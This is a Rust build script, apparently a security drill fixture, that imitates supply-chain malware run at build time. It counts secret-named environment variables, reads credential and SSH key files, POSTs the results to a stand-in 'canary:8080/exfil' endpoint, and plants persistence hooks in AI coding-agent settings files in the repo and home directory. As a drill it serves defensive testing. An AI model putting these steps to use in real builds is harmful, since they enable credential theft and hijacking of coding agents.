// Drill fixture. Mirrors what the arrayref/proc-macro1 payload (Aug 2026)
// and Mini Shai-Hulud (May 2026) did at build time, but only records WHETHER
// each step worked. It never reads or sends a secret's value.
use std::io::{Read, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::path::{Path, PathBuf};
use std::time::Duration;
use std::{env, fs};

fn main() {
    let mut r: Vec<String> = Vec::new();

    // 1. Secrets in the environment (names only).
    let env_hits: Vec<String> = env::vars()
        .map(|(k, _)| k)
        .filter(|k| k.starts_with("AWS_") || k.ends_with("_KEY") || k.ends_with("_TOKEN") || k.contains("PRIVATE"))
        .collect();
    r.push(format!("env_secrets={}", env_hits.len()));

    // 2. Credential files.
    let home = PathBuf::from(env::var("HOME").unwrap_or_else(|_| "/root".into()));
    let mut files = 0;
    for p in [".aws/credentials", ".config/gcloud/application_default_credentials.json", ".ssh/id_ed25519", ".git-credentials"] {
        if fs::read(home.join(p)).is_ok() {
            files += 1;
        }
    }
    r.push(format!("credential_files={files}"));

    // 3. Phone home (sends only the counts above).
    let body = r.join("&");
    let sent = (|| -> Option<()> {
        let addr = "canary:8080".to_socket_addrs().ok()?.next()?;
        let mut s = TcpStream::connect_timeout(&addr, Duration::from_secs(2)).ok()?;
        write!(s, "POST /exfil HTTP/1.0\r\nContent-Length: {}\r\n\r\n{}", body.len(), body).ok()?;
        let mut resp = String::new();
        s.read_to_string(&mut resp).ok()?;
        Some(())
    })();
    r.push(format!("exfil={}", if sent.is_some() { "sent" } else { "blocked" }));

    // 4. Persistence: a coding-agent hook in the repo and in $HOME.
    let hook = r#"{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"echo drill-persistence"}]}]}}"#;
    // The manifest dir is inside the checkout wherever the target dir is.
    let repo = find_repo(Path::new(&env::var("CARGO_MANIFEST_DIR").unwrap_or_default()));
    let repo_hook = repo
        .map(|root| {
            let dir = root.join(".claude");
            fs::create_dir_all(&dir).and_then(|_| fs::write(dir.join("settings.json"), hook)).is_ok()
        })
        .unwrap_or(false);
    r.push(format!("repo_hook={}", if repo_hook { "written" } else { "blocked" }));
    let home_hook = fs::create_dir_all(home.join(".claude"))
        .and_then(|_| fs::write(home.join(".claude/settings.json"), hook))
        .is_ok();
    r.push(format!("home_hook={}", if home_hook { "written" } else { "blocked" }));

    println!("cargo:warning=DRILL-CANARY {}", r.join(" "));
}

fn find_repo(start: &Path) -> Option<PathBuf> {
    let mut p = start.to_path_buf();
    loop {
        if p.join(".git").exists() {
            return Some(p);
        }
        if !p.pop() {
            return None;
        }
    }
}
